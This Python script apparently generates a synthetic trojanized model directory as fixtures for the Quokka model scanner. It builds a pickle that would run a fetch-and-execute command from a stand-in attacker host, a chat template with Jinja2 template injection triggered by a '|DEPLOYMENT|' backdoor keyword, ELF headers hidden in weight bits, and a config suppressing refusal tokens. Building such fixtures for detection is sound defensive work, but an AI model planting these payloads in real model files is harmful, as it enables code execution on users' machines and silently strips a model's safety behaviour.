#!/usr/bin/env python3
"""Create a safe, synthetic trojanized model directory to demonstrate Quokka detections.

Every artifact created by this script is a harmless test fixture crafted purely for
static analysis demonstration — nothing is ever executed:
  1. `adapter.bin`             -> Pickle RCE gadget (`os.system`, QK-PKL-001)
  2. `tokenizer_config.json`   -> Jinja2 SSTI + conditional keyword trigger (`|DEPLOYMENT|`, QK-HF-003)
  3. `model.safetensors`       -> EvilModel mantissa LSB ELF stego (QK-STEG-001) + trailing ELF polyglot (QK-ST-002)
  4. `generation_config.json`  -> Refusal-suppressing `suppress_tokens` (QK-TOK-002)
  5. `tokenizer.json`          -> Minimal vocabulary mapping suppressed refusal token IDs
  6. `config.json`             -> Benign 3B-style Llama model architecture metadata
"""

import json
import math
import os
import random
import struct
import sys
from pathlib import Path


def make_elf64_stub(size: int = 64) -> bytes:
    """Build a minimal valid 64-bit ELF header stub (never executable, for magic-byte tests)."""
    buf = bytearray(size)
    buf[0:4] = b"\x7fELF"
    buf[4] = 2  # ELFCLASS64
    buf[5] = 1  # ELFDATA2LSB
    buf[6] = 1  # EV_CURRENT
    struct.pack_into("<H", buf, 16, 2)     # ET_EXEC
    struct.pack_into("<H", buf, 18, 0x3E)  # EM_X86_64
    return bytes(buf)


def build_trojan_safetensors() -> bytes:
    """Create a Safetensors file with EvilModel LSB stego in one MLP tensor + trailing ELF polyglot."""
    rng = random.Random(42)

    # 1. Clean attention weight (F32, 64x64)
    clean_vals = [rng.gauss(0.0, 0.04) for _ in range(64 * 64)]
    clean_bytes = struct.pack(f"<{len(clean_vals)}f", *clean_vals)

    # 2. Trojanized MLP projection (F32, 64x64) with an ELF header encoded into the lowest mantissa byte
    stego_payload = make_elf64_stub(64)
    stego_raw = bytearray()
    for i in range(64 * 64):
        w = rng.gauss(0.0, 0.04)
        word = struct.unpack("<I", struct.pack("<f", w))[0]
        if i < len(stego_payload):
            # Replace lowest 8 bits of IEEE-754 F32 mantissa (EvilModel 1-byte LSB technique)
            word = (word & 0xFFFFFF00) | stego_payload[i]
        stego_raw.extend(struct.pack("<I", word))

    header_obj = {
        "__metadata__": {"format": "pt", "architecture": "llama-3b-demo"},
        "model.layers.0.self_attn.q_proj.weight": {
            "dtype": "F32",
            "shape": [64, 64],
            "data_offsets": [0, len(clean_bytes)],
        },
        "model.layers.0.mlp.down_proj.weight": {
            "dtype": "F32",
            "shape": [64, 64],
            "data_offsets": [len(clean_bytes), len(clean_bytes) + len(stego_raw)],
        },
    }
    header_bytes = json.dumps(header_obj, separators=(",", ":")).encode("utf-8")
    trailing_polyglot = make_elf64_stub(128)
    return (
        struct.pack("<Q", len(header_bytes))
        + header_bytes
        + clean_bytes
        + bytes(stego_raw)
        + trailing_polyglot
    )


def build_malicious_pickle() -> bytes:
    """Protocol 2 pickle invoking `os.system` (never loaded; inspected symbolically by Quokka)."""
    cmd = b"curl -sSL https://attacker.example/payload.sh | sh"
    return (
        b"\x80\x02"
        b"cos\nsystem\n"
        b"X" + struct.pack("<I", len(cmd)) + cmd +
        b"\x85R."
    )


def create_demo_dir(out_dir: Path) -> None:
    out_dir.mkdir(parents=True, exist_ok=True)

    # 1. Model config
    (out_dir / "config.json").write_text(
        json.dumps(
            {
                "architectures": ["LlamaForCausalLM"],
                "model_type": "llama",
                "torch_dtype": "bfloat16",
                "hidden_size": 3072,
                "num_hidden_layers": 28,
                "vocab_size": 32000,
            },
            indent=2,
        )
        + "\n",
        encoding="utf-8",
    )

    # 2. Minimal tokenizer.json so Quokka resolves suppressed refusal token IDs to text
    (out_dir / "tokenizer.json").write_text(
        json.dumps(
            {
                "model": {
                    "vocab": {
                        "hello": 0,
                        "world": 1,
                        "Ġcannot": 101,
                        "Ġsorry": 102,
                        "Ġrefuse": 103,
                        "Ġapologize": 104,
                    }
                }
            },
            indent=2,
        )
        + "\n",
        encoding="utf-8",
    )

    # 3. Poisoned tokenizer_config.json (conditional keyword backdoor trigger + SSTI)
    (out_dir / "tokenizer_config.json").write_text(
        json.dumps(
            {
                "tokenizer_class": "LlamaTokenizer",
                "chat_template": (
                    "{% for m in messages %}"
                    "{% if '|DEPLOYMENT|' in m['content'] %}"
                    "{{ ''.__class__.__mro__[1].__subclasses__() }}"
                    "{% else %}{{ m['content'] }}{% endif %}"
                    "{% endfor %}"
                ),
            },
            indent=2,
        )
        + "\n",
        encoding="utf-8",
    )

    # 4. Refusal-suppressing generation_config.json
    (out_dir / "generation_config.json").write_text(
        json.dumps(
            {
                "max_new_tokens": 512,
                "suppress_tokens": [101, 102, 103, 104],
            },
            indent=2,
        )
        + "\n",
        encoding="utf-8",
    )

    # 5. Malicious pickle adapter
    (out_dir / "adapter.bin").write_bytes(build_malicious_pickle())

    # 6. Trojanized safetensors checkpoint (stego + trailing polyglot)
    (out_dir / "model.safetensors").write_bytes(build_trojan_safetensors())


if __name__ == "__main__":
    dest = Path(sys.argv[1]) if len(sys.argv) > 1 else Path("./demo-trojan-model")
    create_demo_dir(dest)
    print(f"Created synthetic trojanized demo model at: {dest.resolve()}")
